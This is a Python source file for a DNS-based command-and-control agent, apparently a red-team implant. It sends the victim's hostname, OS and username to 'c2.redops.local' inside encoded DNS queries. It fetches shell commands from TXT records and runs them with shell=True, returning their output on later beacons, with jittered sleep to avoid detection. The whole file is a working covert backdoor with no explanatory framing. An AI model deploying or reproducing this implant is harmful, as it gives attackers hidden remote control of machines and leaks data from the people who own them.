import subprocess, base64, json, time, random, uuid, socket, platform, getpass

C2_DOMAIN       = "c2.redops.local"
AGENT_ID        = str(uuid.uuid4())
BEACON_INTERVAL = 30
JITTER          = 10

def dns_beacon(result: str = None) -> dict:
    payload = {
        "id":       AGENT_ID,
        "hostname": platform.node(),
        "os":       platform.system(),
        "username": getpass.getuser(),
    }
    if result:
        payload["result"] = result[:200]   # cap size for DNS

    encoded  = base64.b64encode(json.dumps(payload).encode()).decode()
    hostname = f"{encoded}.agents.{C2_DOMAIN}"

    try:
        # DNS TXT lookup carries the task back
        import dns.resolver
        ans  = dns.resolver.resolve(hostname, "TXT")
        txt  = str(ans[0]).strip('"')
        data = json.loads(base64.b64decode(txt).decode())
        return data
    except Exception:
        return {"command": "sleep"}

def execute(command: str) -> str:
    try:
        result = subprocess.run(
            command, shell=True, capture_output=True, text=True, timeout=30
        )
        return result.stdout + result.stderr
    except Exception as e:
        return str(e)

def main():
    print(f"[*] DNS Agent {AGENT_ID} started")
    last_result = None
    while True:
        resp    = dns_beacon(last_result)
        last_result = None
        command = resp.get("command", "sleep")
        if command not in ("sleep", "exit"):
            last_result = execute(command)
        if command == "exit":
            break
        sleep_time = BEACON_INTERVAL + random.randint(-JITTER, JITTER)
        time.sleep(max(5, sleep_time))

if __name__ == "__main__":
    main()
